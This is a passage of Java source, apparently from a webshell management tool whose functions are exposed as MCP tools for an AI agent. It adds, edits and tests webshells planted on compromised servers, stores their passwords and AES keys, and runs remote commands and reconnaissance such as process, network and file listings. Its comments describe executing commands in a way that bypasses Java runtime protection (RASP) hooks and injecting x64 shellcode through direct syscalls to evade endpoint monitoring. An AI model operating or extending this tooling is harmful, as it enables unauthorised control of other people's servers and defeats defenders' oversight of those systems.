                    if (!sh.initShellOpertion()) throw new RuntimeException("Shell \u521d\u59cb\u5316\u5931\u8d25(encoding\u56de\u9000)");
                    return;
                }
                try { Db.updateShell(sh); } catch (Exception ignored) {}
            } else {
                sh.setEncoding(cur);
            }
        } catch (RuntimeException re) {
            throw re;
        } catch (Exception ignored) {
            sh.setEncoding(safeEncoding(dbEncoding));
        }
    }

    /**
     * Auto-detect remote console encoding after connect.
     * Priority: chcp / locale -> score candidates -> OS heuristic.
     * When persist=true and result differs from DB, write back via Db.updateShell.
     */
    private void applyAutoEncoding(ShellEntity sh, String dbEncoding, boolean persist) {
        try {
            String detected = detectRemoteEncoding(sh);
            String cur = safeEncoding(sh.getEncoding());
            if (detected == null || detected.isEmpty()) detected = cur;
            if (!detected.equalsIgnoreCase(cur)) {
                sh.setEncoding(detected);
                // re-init so payload re-decodes basicsInfo with correct charset
                try { if (sh.getPayloadModule() != null) sh.getPayloadModule().close(); } catch (Exception ignored) {}
                if (!sh.initShellOpertion()) {
                    // fallback to previous
                    sh.setEncoding(cur);
                    if (!sh.initShellOpertion()) throw new RuntimeException("Shell \u521d\u59cb\u5316\u5931\u8d25(encoding\u56de\u9000)");
                    return;
                }
            } else {
                sh.setEncoding(cur); // sync module charset
            }
            if (persist) {
                String finalEnc = safeEncoding(sh.getEncoding());
                if (dbEncoding == null || dbEncoding.isEmpty() || !finalEnc.equalsIgnoreCase(dbEncoding)) {
                    try { Db.updateShell(sh); } catch (Exception ignored) {}
                }
            }
        } catch (RuntimeException re) {
            throw re;
        } catch (Exception ignored) {
            sh.setEncoding(safeEncoding(sh.getEncoding()));
        }
    }

    /**
     * MCP tool: force detect remote encoding, optionally persist to DB.
     * Always re-detects (ignores cache encoding trust).
     */
    private String shellDetectEncoding(Map<String, Object> a) {
        String sid = (String) a.get("shellId");
        if (sid == null || sid.isEmpty()) return "\u7f3a\u5c11 shellId";
        boolean persist = true;
        if (a.containsKey("persist")) {
            String p = String.valueOf(a.get("persist"));
            persist = !("false".equalsIgnoreCase(p) || "0".equals(p) || "no".equalsIgnoreCase(p));
        }
        // force re-detect via encoding=auto path
        java.util.HashMap<String, Object> args = new java.util.HashMap<>();
        args.put("shellId", sid);
        args.put("encoding", "auto");
        // temporarily connect; applyAutoEncoding always runs on forceAuto
        // but persist controlled here: do detect manually for report
        closeShell(sid);
        ShellEntity sh = getShell(args);
        String before = sh.getEncoding() == null ? "" : sh.getEncoding().trim();
        sh.setEncoding(safeEncoding(before));
        if (!sh.initShellOpertion()) return "\u8fde\u63a5\u5931\u8d25\uff0c\u65e0\u6cd5\u68c0\u6d4b encoding";
        String detected = detectRemoteEncoding(sh);
        if (detected == null || detected.isEmpty()) detected = safeEncoding(before);

        String probe = "";
        try {
            Payload pl = sh.getPayloadModule();
            String os = pl != null ? pl.getOsInfo() : "";
            boolean isWin = os != null && os.toLowerCase().contains("win");
            probe = isWin ? pl.execCommand("chcp") : pl.execCommand("locale charmap 2>/dev/null || echo $LANG");
            if (probe != null && probe.length() > 200) probe = probe.substring(0, 200);
        } catch (Exception ignored) {}

        boolean changed = !detected.equalsIgnoreCase(safeEncoding(before));
        if (changed) {
            sh.setEncoding(detected);
            try { if (sh.getPayloadModule() != null) sh.getPayloadModule().close(); } catch (Exception ignored) {}
            if (!sh.initShellOpertion()) {
                sh.setEncoding(safeEncoding(before));
                sh.initShellOpertion();
                return "\u68c0\u6d4b\u5230 " + detected + " \u4f46\u91cd\u521d\u59cb\u5316\u5931\u8d25\uff0c\u5df2\u56de\u9000 " + safeEncoding(before);
            }
        } else {
            sh.setEncoding(detected);
        }
        shellCache.put(sid, sh);
        boolean saved = false;
        if (persist && (before.isEmpty() || changed)) {
            try { saved = Db.updateShell(sh) > 0; } catch (Exception e) { saved = false; }
        }
        StringBuilder sb = new StringBuilder();
        sb.append("shellId: ").append(sid).append("\n");
        sb.append("before: ").append(before.isEmpty() ? "(empty)" : before).append("\n");
        sb.append("detected: ").append(detected).append("\n");
        sb.append("changed: ").append(changed).append("\n");
        sb.append("persisted: ").append(saved).append("\n");
        if (probe != null && !probe.isEmpty()) sb.append("probe: ").append(probe.trim()).append("\n");
        return sb.toString();
    }

    /**
     * Detect remote encoding.
     * 1) Windows: chcp -> 936/GBK, 65001/UTF-8, 950/BIG5, 54936/GB18030
     * 2) Linux: locale charmap / $LANG
     * 3) Score candidates by running a tiny probe under each charset
     * 4) OS fallback
     */
    private String detectRemoteEncoding(ShellEntity sh) {
        Payload pl = sh.getPayloadModule();
        if (pl == null) return safeEncoding(sh.getEncoding());

        String os = "";
        try { os = pl.getOsInfo(); } catch (Exception ignored) {}
        boolean isWin = os != null && os.toLowerCase().contains("win");

        // --- stage 0: target's own report beats any code-page guess ---
        // Java payloads decode every parameter with Charset.defaultCharset(), i.e.
        // file.encoding. Since JDK 18 (JEP 400) that is UTF-8 regardless of the OEM
        // code page, so on a GBK Windows box chcp says 936 while the payload really
        // wants UTF-8 -- the two disagree and only the target knows. BasicInfoModule
        // dumps all system properties, so the value is already in the basics info.
        try {
            String basics = pl.getBasicsInfo();
            if (basics != null) {
                java.util.regex.Matcher m = java.util.regex.Pattern
                        .compile("file\\.encoding\\s*:\\s*(\\S+)").matcher(basics);
                if (m.find()) {
                    String cs = m.group(1).trim();
                    if (cs.length() > 0) return cs;
                }
            }
        } catch (Exception ignored) {}

        // --- stage 1: code page / locale (ASCII digits survive wrong decode) ---
        try {
            String probe = isWin
                    ? pl.execCommand("chcp")
                    : pl.execCommand("locale charmap 2>/dev/null || echo $LANG");
            String fromProbe = parseEncodingFromProbe(probe, isWin);
            if (fromProbe != null) return fromProbe;
        } catch (Exception ignored) {}

        // --- stage 2: score candidates with sample output ---
        String[] candidates = isWin
                ? new String[]{"GBK", "GB18030", "UTF-8", "BIG5", "CP850"}
                : new String[]{"UTF-8", "GBK", "GB18030", "ISO-8859-1"};
        // Prefer DB value first if present
        String dbHint = safeEncoding(sh.getEncoding());
        java.util.LinkedHashSet<String> ordered = new java.util.LinkedHashSet<>();
        ordered.add(dbHint);
        for (String c : candidates) ordered.add(c);

        String best = dbHint;
        int bestScore = Integer.MIN_VALUE;
        String saved = safeEncoding(sh.getEncoding());
        for (String cand : ordered) {
            try {
                sh.setEncoding(cand);
                String sample = isWin
                        ? pl.execCommand("cmd /c echo \u4e2d\u6587& chcp")
                        : pl.execCommand("printf '\\xe4\\xb8\\xad\\xe6\\x96\\x87\\n'; locale charmap 2>/dev/null; echo $LANG");
                int score = scoreDecodedText(sample, cand, isWin);
                if (score > bestScore) {
                    bestScore = score;
                    best = cand;
                }
            } catch (Exception ignored) {}
        }
        // restore before caller decides re-init
        sh.setEncoding(saved);

        if (bestScore > 0) return best;

        // --- stage 3: OS heuristic ---
        return isWin ? "GBK" : "UTF-8";
    }

    /** Parse chcp / locale output into charset name. */
    private static String parseEncodingFromProbe(String probe, boolean isWin) {
        if (probe == null || probe.isEmpty()) return null;
        String p = probe.toLowerCase();
        // Prefer explicit "Active code page: NNN" / "cpNNN"
        java.util.regex.Matcher m = java.util.regex.Pattern
                .compile("(?:code\\s*page|cp)\\s*[:\\s]*([0-9]{3,5})")
                .matcher(p);
        if (m.find()) {
            String mapped = mapCodePage(m.group(1));
            if (mapped != null) return mapped;
        }
        // bare digits common in chcp output
        m = java.util.regex.Pattern.compile("\\b(65001|54936|936|950|437|850)\\b").matcher(p);
        if (m.find()) {
            String mapped = mapCodePage(m.group(1));
            if (mapped != null) return mapped;
        }
        // text hints
        if (p.contains("gb18030")) return "GB18030";
        if (p.contains("gbk") || p.contains("gb2312") || p.contains("gb 2312")) return "GBK";
        if (p.contains("big5")) return "BIG5";
        if (p.contains("utf-8") || p.contains("utf8")) return "UTF-8";
        if (p.contains("zh_cn.gbk") || p.contains("zh_cn.gb2312")) return "GBK";
        if (p.contains("zh_tw") && p.contains("big5")) return "BIG5";
        if (!isWin && (p.contains("ansi_x3.4") || p.contains("ascii"))) return "UTF-8";
        return null;
    }

    private static String mapCodePage(String cp) {
        if (cp == null) return null;
        switch (cp.trim()) {
            case "936": return "GBK";
            case "54936": return "GB18030";
            case "65001": return "UTF-8";
            case "950": return "BIG5";
            case "437":
            case "850": return "CP850";
            default: return null;
        }
    }

    /**
     * Higher is better. Rewards CJK + codepage hints; penalizes replacement/mojibake.
     */
    private static int scoreDecodedText(String text, String cand, boolean isWin) {
        if (text == null) return Integer.MIN_VALUE / 2;
        int score = 0;
        int cjk = 0, repl = 0, mojibake = 0, ascii = 0;
        for (int i = 0; i < text.length(); i++) {
            char c = text.charAt(i);
            if (c == '\ufffd') repl++;
            else if (c >= 0x4E00 && c <= 0x9FFF) cjk++;
            else if (c < 128) ascii++;
            // common UTF-8-as-Latin1 / GBK-as-UTF8 mojibake markers
            if (c == '\u00c3' || c == '\u00e2' || c == '\u00c2' || c == '\ufffd') mojibake++;
            if (c == '\u00e6' || c == '\u00e5' || c == '\u00e4') mojibake++; // utf8 chinese misread
        }
        score += cjk * 8;
        score += Math.min(ascii, 40);
        score -= repl * 20;
        score -= mojibake * 3;
        // bonus if probe text aligns with candidate
        String low = text.toLowerCase();
        if ("GBK".equalsIgnoreCase(cand) && (low.contains("936") || cjk > 0)) score += 30;
        if ("UTF-8".equalsIgnoreCase(cand) && (low.contains("65001") || low.contains("utf-8") || low.contains("utf8"))) score += 30;
        if ("BIG5".equalsIgnoreCase(cand) && low.contains("950")) score += 30;
        if ("GB18030".equalsIgnoreCase(cand) && low.contains("54936")) score += 30;
        if (isWin && "UTF-8".equalsIgnoreCase(cand) && low.contains("936")) score -= 40;
        if (isWin && "GBK".equalsIgnoreCase(cand) && low.contains("65001")) score -= 20;
        return score;
    }

    static void closeShell(String sid) {
        if (sid != null) {
            shellCache.invalidate(sid);
        }
    }

    private int toInt(Object v, int def) {
        if (v == null) return def;
        if (v instanceof Number) return ((Number) v).intValue();
        try { return Integer.parseInt(v.toString()); } catch (Exception e) { return def; }
    }
    private long toLong(Object v, long def) {
        if (v == null) return def;
        if (v instanceof Number) return ((Number) v).longValue();
        try { return Long.parseLong(v.toString()); } catch (Exception e) { return def; }
    }

    private String shellSearch(Map<String, Object> a) {
        String kwRaw = (String) a.get("keyword");
        if (kwRaw == null || kwRaw.isEmpty()) return "\u8bf7\u63d0\u4f9b\u641c\u7d22\u5173\u952e\u5b57";
        String kw = kwRaw.toLowerCase();
        Vector<Vector<String>> rows = Db.getAllShell();
        if (rows.size() <= 1) return "\u65e0 Shell \u8bb0\u5f55";
        rows.remove(0);
        StringBuilder sb = new StringBuilder();
        int found = 0;
        for (Vector<String> row : rows) {
            String line = row.get(0) + " " + (row.size()>1?row.get(1):"") + " " + (row.size()>15?row.get(15):"");
            if (line.toLowerCase().contains(kw)) {
                sb.append(row.get(0)).append(" | ").append(row.size()>1?row.get(1):"").append(" | ").append(row.size()>5?row.get(5):"").append(" | ").append(row.size()>15?row.get(15):"").append("\n");
                found++;
            }
        }
        return found > 0 ? "\u627e\u5230 " + found + " \u4e2a:\n" + sb.toString() : "\u672a\u627e\u5230\u5339\u914d \"" + kw + "\" \u7684 Shell";
    }

    private String shellCount(Map<String, Object> a) {
        String group = (String) a.getOrDefault("group", "/");
        Vector<Vector<String>> rows = "/".equals(group) ? Db.getAllShell() : Db.getAllShell(group);
        int total = rows.size() > 0 ? rows.size() - 1 : 0;
        return "Shell \u603b\u6570: " + total + " (\u5206\u7ec4: " + group + ")";
    }

    // --- Shell CRUD ---
    private String shellList(Map<String, Object> a) {
        String group = (String) a.getOrDefault("group", "/");
        Vector<Vector<String>> rows = "/".equals(group) ? Db.getAllShell() : Db.getAllShell(group);
        if (rows.size() > 1) rows.remove(0);
        StringBuilder sb = new StringBuilder();
        for (Vector<String> row : rows) {
            String sid = row.get(0); String url = row.size()>1?row.get(1):""; String payload = row.size()>4?row.get(4):"";
            String cryption = row.size()>5?row.get(5):""; String remark = row.size()>15?row.get(15):"";
            sb.append(sid).append(" | ").append(url).append(" | ").append(payload).append("+").append(cryption);
            if (!remark.isEmpty()) sb.append(" | ").append(remark); sb.append("\n");
        }
        return sb.length()>0 ? sb.toString() : "\u65e0 Shell \u8bb0\u5f55";
    }

    private String shellGet(Map<String, Object> a) { return getShell(a).toString(); }

    private String shellAdd(Map<String, Object> a) {
        ShellEntity sh = new ShellEntity();
        sh.setId(UUID.randomUUID().toString());
        sh.setUrl((String) a.get("url"));
        sh.setPassword((String) a.get("password"));
        sh.setSecretKey((String) a.get("secretKey"));
        sh.setPayload((String) a.get("payload"));
        sh.setCryption((String) a.get("cryption"));
        sh.setEncoding((String) a.getOrDefault("encoding", "Auto"));
        if (a.containsKey("remark")) sh.setRemark((String) a.get("remark"));
        if (a.containsKey("headers")) sh.setHeader((String) a.get("headers"));
        if (a.containsKey("proxyType")) sh.setProxyType((String) a.get("proxyType"));
        if (a.containsKey("proxyHost")) sh.setProxyHost((String) a.get("proxyHost"));
        if (a.containsKey("proxyPort")) sh.setProxyPort(toInt(a.get("proxyPort"), 8080));
        if (a.containsKey("connTimeout")) sh.setConnTimeout(toInt(a.get("connTimeout"), 60000));
        if (a.containsKey("readTimeout")) sh.setReadTimeout(toInt(a.get("readTimeout"), 60000));
        if (a.containsKey("c2Profile")) sh.setC2ProfileName((String) a.get("c2Profile"));
        if (a.containsKey("maxRetry")) sh.setMaxErrRetry(toInt(a.get("maxRetry"), 3));
        if (Db.addShell(sh) > 0) { sh.setGroup("/");
            return "\u6dfb\u52a0\u6210\u529f! Shell ID: " + sh.getId();
        }
        return "\u6dfb\u52a0\u5931\u8d25";
    }

    private String shellEdit(Map<String, Object> a) {
        ShellEntity sh = getShell(a);
        if (a.containsKey("url")) sh.setUrl((String) a.get("url"));
        if (a.containsKey("password")) sh.setPassword((String) a.get("password"));
        if (a.containsKey("secretKey")) sh.setSecretKey((String) a.get("secretKey"));
        if (a.containsKey("payload")) sh.setPayload((String) a.get("payload"));
        if (a.containsKey("cryption")) sh.setCryption((String) a.get("cryption"));
        if (a.containsKey("encoding")) sh.setEncoding((String) a.get("encoding"));
        if (a.containsKey("remark")) sh.setRemark((String) a.get("remark"));
        if (a.containsKey("headers")) sh.setHeader((String) a.get("headers"));
        if (a.containsKey("proxyType")) sh.setProxyType((String) a.get("proxyType"));
        if (a.containsKey("proxyHost")) sh.setProxyHost((String) a.get("proxyHost"));
        if (a.containsKey("proxyPort")) sh.setProxyPort(toInt(a.get("proxyPort"), 8080));
        if (a.containsKey("connTimeout")) sh.setConnTimeout(toInt(a.get("connTimeout"), 60000));
        if (a.containsKey("readTimeout")) sh.setReadTimeout(toInt(a.get("readTimeout"), 60000));
        if (a.containsKey("reqLeft")) sh.setReqLeft((String) a.get("reqLeft"));
        if (a.containsKey("reqRight")) sh.setReqRight((String) a.get("reqRight"));
        if (a.containsKey("c2Profile")) sh.setC2ProfileName((String) a.get("c2Profile"));
        int n = Db.updateShell(sh);
        // \u914d\u7f6e\u53d8\u66f4\u540e\u5fc5\u987b\u6e05\u7f13\u5b58\uff0c\u5426\u5219 encoding \u7b49\u4ecd\u7528\u65e7\u4f1a\u8bdd
        if (n > 0) closeShell(sh.getId());
        return n > 0 ? "\u7f16\u8f91\u6210\u529f" : "\u7f16\u8f91\u5931\u8d25";
    }

    private String shellClone(Map<String, Object> a) {
        ShellEntity src = getShell(a);
        ShellEntity clone = new ShellEntity();
        clone.setId(UUID.randomUUID().toString());
        clone.setUrl(a.containsKey("newUrl") ? (String)a.get("newUrl") : src.getUrl());
        clone.setPassword(src.getPassword()); clone.setSecretKey(src.getSecretKey());
        clone.setPayload(src.getPayload()); clone.setCryption(src.getCryption());
        clone.setEncoding(src.getEncoding());
        if (src.getRemark() != null) clone.setRemark(src.getRemark() + " (clone)");
        if (Db.addShell(clone) > 0) return "\u514b\u9686\u6210\u529f! \u65b0 Shell ID: " + clone.getId() + " URL: " + clone.getUrl();
        return "\u514b\u9686\u5931\u8d25";
    }

    private String shellBatchTest(Map<String, Object> a) throws InterruptedException {
        String group = (String) a.getOrDefault("group", "/");
        Vector<Vector<String>> rows = "/".equals(group) ? Db.getAllShell() : Db.getAllShell(group);
        if (rows.size() <= 1) return "\u65e0 Shell \u53ef\u6d4b\u8bd5";
        rows.remove(0);
        int total = rows.size();
        int done = 0;
        StringBuilder sb = new StringBuilder(); int ok = 0, fail = 0;
        for (Vector<String> row : rows) {
            McpTaskManager.checkCancelledNow();
            String sid = row.get(0);
            String url = row.size()>1 ? row.get(1) : "";
            done++;
            McpTaskManager.emitProgress(done, (double) total, "testing " + done + "/" + total + ": " + sid);
            // Try from cache first
            ShellEntity cached = shellCache.get(sid);
            if (cached != null && cached.getPayloadModule() != null) {
                try {
                    cached.getPayloadModule().getBasicsInfo();
                    String line = "[OK-\u7f13\u5b58] " + sid + " " + url + "\n";
                    sb.append(line);
                    McpTaskManager.emitOutput(line);
                    ok++; continue;
                } catch (Exception e) { shellCache.invalidate(sid); }
            }
            try {
                java.util.HashMap<String, Object> args = new java.util.HashMap<>();
                args.put("shellId", sid);
                ShellEntity sh = getShellInit(args);
                String line = "[OK] " + sid + " " + url + " encoding=" + safeEncoding(sh.getEncoding()) + "\n";
                sb.append(line);
                McpTaskManager.emitOutput(line);
                ok++;
            } catch (Exception ex) {
                shellCache.invalidateOnError(sid, ex);
                String line = "[ERR] " + sid + " " + ex.getMessage() + "\n";
                sb.append(line);
                McpTaskManager.emitOutput(line);
                fail++;
            }
        }
        return "\u6279\u91cf\u6d4b\u8bd5: " + ok + " \u6210\u529f, " + fail + " \u5931\u8d25\n" + sb.toString();
    }

    private String shellDelete(Map<String, Object> a) {
        String sid = (String) a.get("shellId");
        if (Db.removeShell(sid) > 0) {
            closeShell(sid);
            return "\u5220\u9664\u6210\u529f";
        }
        return "\u5220\u9664\u5931\u8d25";
    }

    // --- System Info ---
    private String shellInfo(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        String info = pl.getBasicsInfo();
        String enc = safeEncoding(sh.getEncoding());
        StringBuilder sb = new StringBuilder();
        // \u4eff GUI \u8fde\u63a5\u9762\u677f\u7ed3\u6784\u5316\u8f93\u51fa (\u6838\u5fc3 8 \u9879)
        sb.append("URL: ").append(sh.getUrl() == null ? "" : sh.getUrl()).append("\n");
        sb.append("\u4e3b\u673a\u540d: ").append(basicInfoValue(info, "COMPUTERNAME")).append("\n");
        sb.append("\u7528\u6237: ").append(basicInfoValue(info, "CurrentUser")).append("\n");
        String iplist = basicInfoValue(info, "IPList");
        String ip = firstIpv4(iplist);
        sb.append("IP: ").append(ip.isEmpty() ? iplist : ip).append(iplist.isEmpty() ? "" : " (\u5168\u91cf: " + iplist + ")").append("\n");
        sb.append("OS: ").append(osName(basicInfoValue(info, "OsInfo"))).append("\n");
        String real = basicInfoValue(info, "RealFile");
        if (real.isEmpty()) real = pl.currentDir();
        sb.append("Webshell \u8def\u5f84: ").append(real).append("\n");
        sb.append("Shell \u7c7b\u578b: ").append(sh.getPayload()).append(" + ").append(sh.getCryption()).append("\n");
        String key = sh.getSecretKey();
        sb.append("AES Key: ").append(key == null ? "" : key).append("\n");
        sb.append("\u5bc6\u7801: ").append(sh.getPassword() == null ? "" : sh.getPassword()).append("\n");
        sb.append("encoding: ").append(enc).append("\n");
        // \u7cfb\u7edf\u5173\u952e\u4fe1\u606f (basicsInfo \u63d0\u53d6)
        sb.append("\u6587\u4ef6\u7cfb\u7edf\u6839: ").append(basicInfoValue(info, "FileRoot")).append("\n");
        sb.append("\u5f53\u524d\u76ee\u5f55: ").append(basicInfoValue(info, "CurrentDir")).append("\n");
        sb.append("\u4e34\u65f6\u76ee\u5f55: ").append(basicInfoValue(info, "TempDirectory")).append("\n");
        sb.append("\u8fdb\u7a0b\u67b6\u6784: ").append(basicInfoValue(info, "ProcessArch")).append("\n");
        sb.append("\u7cfb\u7edf\u4fe1\u606f: ").append(basicInfoValue(info, "OsInfo")).append("\n");
        sb.append("\u73af\u5883\u53d8\u91cf USERDOMAIN: ").append(basicInfoValue(info, "USERDOMAIN")).append("\n");
        sb.append("\u73af\u5883\u53d8\u91cf LOGONSERVER: ").append(basicInfoValue(info, "LOGONSERVER")).append("\n");
        sb.append("\u73af\u5883\u53d8\u91cf windir: ").append(basicInfoValue(info, "windir")).append("\n");
        sb.append("JAVA_HOME(java.home): ").append(basicInfoValue(info, "java.home")).append("\n");
        sb.append("JDK \u7248\u672c(java.version): ").append(basicInfoValue(info, "java.version")).append("\n");
        if (info == null || info.isEmpty()) return sb.toString() + " | (basicsInfo empty)";
        return sb.toString();
    }

    /** \u4ece basicsInfo (\u7cfb\u7edf\u5c5e\u6027\u5168\u91cf) \u63d0\u53d6\u67d0\u4e2a key \u7684\u503c */
    private static String basicInfoValue(String info, String key) {
        if (info == null) return "";
        String prefix = key + " : ";
        int i = info.indexOf(prefix);
        if (i < 0) { prefix = key + ":"; i = info.indexOf(prefix); }
        if (i < 0) return "";
        int start = i + prefix.length();
        int end = info.indexOf("\n", start);
        String v = (end < 0 ? info.substring(start) : info.substring(start, end)).trim();
        return v;
    }

    /** IPList \u91cc\u53d6\u7b2c\u4e00\u4e2a IPv4 (ipv6 \u548c %scope \u6392\u9664) */
    private static String firstIpv4(String iplist) {
        if (iplist == null || iplist.isEmpty()) return "";
        for (String p : iplist.split(",")) {
            String t = p.trim();
            if (t.matches("\\d{1,3}(\\.\\d{1,3}){3}")) return t;
        }
        return "";
    }

    /** OsInfo (\u4f8b: os.name: Windows 11 os.version: 10.0 os.arch: amd64) \u7b80\u5316\u4e3a\u53ef\u8bfb\u540d */
    private static String osName(String osInfo) {
        if (osInfo == null || osInfo.isEmpty()) return "";
        String name = "";
        String ver = "";
        int ni = osInfo.indexOf("os.name:");
        if (ni >= 0) {
            String tail = osInfo.substring(ni + 8).trim();
            int next = tail.indexOf("os.");
            name = (next < 0 ? tail : tail.substring(0, next)).trim();
        }
        int vi = osInfo.indexOf("os.version:");
        if (vi >= 0) {
            String tail = osInfo.substring(vi + 11).trim();
            int next = tail.indexOf("os.");
            ver = (next < 0 ? tail : tail.substring(0, next)).trim();
        }
        return ver.isEmpty() ? name : name + " (" + ver + ")";
    }

    private String shellTest(Map<String, Object> a) {
        // \u7edf\u4e00\u8d70 getShellInit\uff0c\u4fdd\u8bc1 encoding \u88ab\u5e26\u5165/\u81ea\u52a8\u8865\u9f50
        try {
            ShellEntity sh = getShellInit(a);
            String info = sh.getPayloadModule().getBasicsInfo();
            String first = (info != null && !info.isEmpty()) ? info.split("\n")[0] : "";
            return "\u8fde\u63a5\u6d4b\u8bd5\u6210\u529f | encoding=" + safeEncoding(sh.getEncoding()) + " | " + first;
        } catch (Exception e) {
            java.io.StringWriter sw = new java.io.StringWriter();
            e.printStackTrace(new java.io.PrintWriter(sw));
            String trace = sw.toString();
            String[] lines = trace.split("\n");
            if (lines.length > 40) {
                StringBuilder sb = new StringBuilder();
                for (int i = 0; i < 40; i++) sb.append(lines[i]).append("\n");
                trace = sb.toString() + "... (truncated)";
            }
            return "\u8fde\u63a5\u6d4b\u8bd5\u5931\u8d25: " + (e.getMessage() != null ? e.getMessage() : e.getClass().getSimpleName()) + "\n" + trace;
        }
    }

    private String processList(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a); Payload pl = sh.getPayloadModule();
        String cmd = pl.getOsInfo().toLowerCase().contains("win") ? "tasklist" : "ps aux";
        String r = pl.execCommand(cmd); 
        return r;
    }

    private String fileSearch(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a); Payload pl = sh.getPayloadModule();
        String pattern = (String) a.get("pattern");
        if (pattern == null || pattern.isEmpty()) return "\u8bf7\u63d0\u4f9b pattern \u53c2\u6570";
        String path = (String) a.getOrDefault("path", pl.currentDir());
        java.util.regex.Pattern re = globToRegex(pattern);
        StringBuilder sb = new StringBuilder();
        int found = 0;
        // Recursive search via getFile()
        java.util.LinkedList<String> dirs = new java.util.LinkedList<>();
        java.util.HashSet<String> seen = new java.util.HashSet<>();
        dirs.add(path);
        int scanned = 0;
        String firstError = null;
        while (!dirs.isEmpty() && scanned < 2000) {
            String dir = dirs.poll();
            if (dir == null || !seen.add(dir.toLowerCase())) continue;
            try {
                core.shell.GFile[] files = pl.getFile(dir);
                if (files == null) continue;
                for (core.shell.GFile f : files) {
                    scanned++;
                    if (f.isDirectory()) { dirs.add(f.getAbsolutePath()); continue; }
                    if (re.matcher(String.valueOf(f.getName())).matches()) {
                        sb.append(f.getAbsolutePath()).append(" (").append(f.length()).append(" bytes)\n");
                        found++;
                    }
                }
            } catch (Exception e) {
                // Was "catch (Exception ignored)" - a single unreadable directory
                // silently produced "not found" for the whole search.
                if (firstError == null) firstError = dir + " -> " + e.getMessage();
            }
        }
        if (found > 0) return "\u627e\u5230 " + found + " \u4e2a\u6587\u4ef6:\n" + sb.toString();
        return "\u672a\u627e\u5230\u5339\u914d " + pattern + " \u7684\u6587\u4ef6 (\u5df2\u626b\u63cf " + scanned + " \u9879"
                + (firstError != null ? ", \u90e8\u5206\u76ee\u5f55\u8bfb\u53d6\u5931\u8d25: " + firstError : "") + ")";
    }

    /** Shell-style glob (*, ?) -> case-insensitive regex matched against the file name. */
    private static java.util.regex.Pattern globToRegex(String glob) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < glob.length(); i++) {
            char c = glob.charAt(i);
            switch (c) {
                case '*': sb.append(".*"); break;
                case '?': sb.append('.'); break;
                case '.': case '\\': case '+': case '(': case ')': case '[': case ']':
                case '{': case '}': case '^': case '$': case '|':
                    sb.append('\\').append(c); break;
                default: sb.append(c);
            }
        }
        return java.util.regex.Pattern.compile(sb.toString(), java.util.regex.Pattern.CASE_INSENSITIVE);
    }

    private String netInfo(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a); Payload pl = sh.getPayloadModule();
        boolean isWin = pl.getOsInfo().toLowerCase().contains("win");
        String cmd = isWin ? "netstat -ano" : "netstat -tlnp 2>/dev/null || ss -tlnp";
        String r = pl.execCommand(cmd); 
        return r;
    }

    // --- Command ---
    private String shellExec(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        String command = (String) a.get("command");
        String osHint = (String) a.get("os"); // optional override: "win" or "linux"
        if (osHint == null) osHint = pl.getOsInfo();
        boolean isWin = osHint != null && osHint.toLowerCase().contains("win");
        // Wrap multi-line commands
        if (isWin && !command.toLowerCase().startsWith("cmd") && command.contains("\n")) {
            command = "cmd /c " + command.replace("\n", " & ");
        }
        String result = pl.execCommand(command);
        if (result == null || result.isEmpty()) return "(\u65e0\u8f93\u51fa)";
        return result;
    }

    /** JVM-level exec (Java payload only): target module JvmExecModule reaches native create/forkAndExec
     *  via Unsafe.allocateInstance, bypassing every Java-layer RASP hook. mode auto|unsafe|reflect|pb. */
    private String shellExecJvm(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        if (!"JavaDynamicPayload".equals(sh.getPayload())) {
            return "shell_exec_jvm \u4ec5\u652f\u6301 JavaDynamicPayload (\u5f53\u524d: " + sh.getPayload() + ")";
        }
        try {
            java.lang.reflect.Method m = pl.getClass().getMethod("jvmExec", String.class, String.class);
            String mode = str(a.get("mode"));
            String command = (String) a.get("command");
            if (command == null || command.trim().isEmpty()) return "\u7f3a\u5c11\u53c2\u6570: command";
            String result = (String) m.invoke(pl, command, mode == null ? "auto" : mode);
            if (result == null || result.isEmpty()) return "(\u65e0\u8f93\u51fa)";
            return result;
        } catch (java.lang.reflect.InvocationTargetException ite) {
            Throwable c = ite.getCause() != null ? ite.getCause() : ite;
            return "\u6267\u884c\u5931\u8d25: " + briefTrace(c);
        } catch (Exception e) {
            return "\u6267\u884c\u5931\u8d25: " + e;
        }
    }

    /** JVM-level x64 shellcode (Java payload only): target module JvmShellcodeModule stages a direct-syscall trampoline in
     *  the JIT code cache, allocates an RWX page by syscall number and jumps into the payload inside java.exe. No DLL/JNA/
     *  JNI/thread/child process and no kernel32/ntdll export call. Output: the payload's stdout/stderr are captured (process
     *  std handles -> DELETE_ON_CLOSE temp file, read back by NtReadFile) and returned under "----- stdout -----"; shellcode
     *  may also write into the {cap,len,data} buffer it receives in rdx ("----- out -----"). shellcode = hex text, or base64
     *  when base64=1; capture=0 disables the std-handle redirection. cmd=whoami|dir|type|ps|env (+arg) runs a built-in preset:
     *  recon commands implemented with Win32 APIs inside the JVM, i.e. no child process at all. */
    private String jvmShellcode(Map<String, Object> a) {
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        if (!"JavaDynamicPayload".equals(sh.getPayload())) {
            return "jvm_shellcode \u4ec5\u652f\u6301 JavaDynamicPayload (\u5f53\u524d: " + sh.getPayload() + ")";
        }
        try {
            String sc = str(a.get("shellcode"));
            String cmd = str(a.get("cmd"));
            if ((sc == null || sc.trim().isEmpty()) && (cmd == null || cmd.trim().isEmpty())) return "\u7f3a\u5c11\u53c2\u6570: shellcode (hex \u6587\u672c) \u6216 cmd (whoami|dir|type|ps|env)";
            boolean debug = "1".equals(str(a.get("debug")));
            String result;
            if (sc == null || sc.trim().isEmpty()) {                       // built-in in-process command preset
                java.lang.reflect.Method m = pl.getClass().getMethod("jvmCmd", String.class);
                String arg = str(a.get("arg"));
                result = (String) m.invoke(pl, cmd.trim() + (arg == null || arg.isEmpty() ? "" : " " + arg));
            } else if ("1".equals(str(a.get("base64")))) {
                byte[] raw = java.util.Base64.getDecoder().decode(sc.trim());
                java.lang.reflect.Method m = pl.getClass().getMethod("jvmShellcode", byte[].class);
                result = (String) m.invoke(pl, new Object[]{raw});
            } else {
                boolean capture = !"0".equals(str(a.get("capture")));
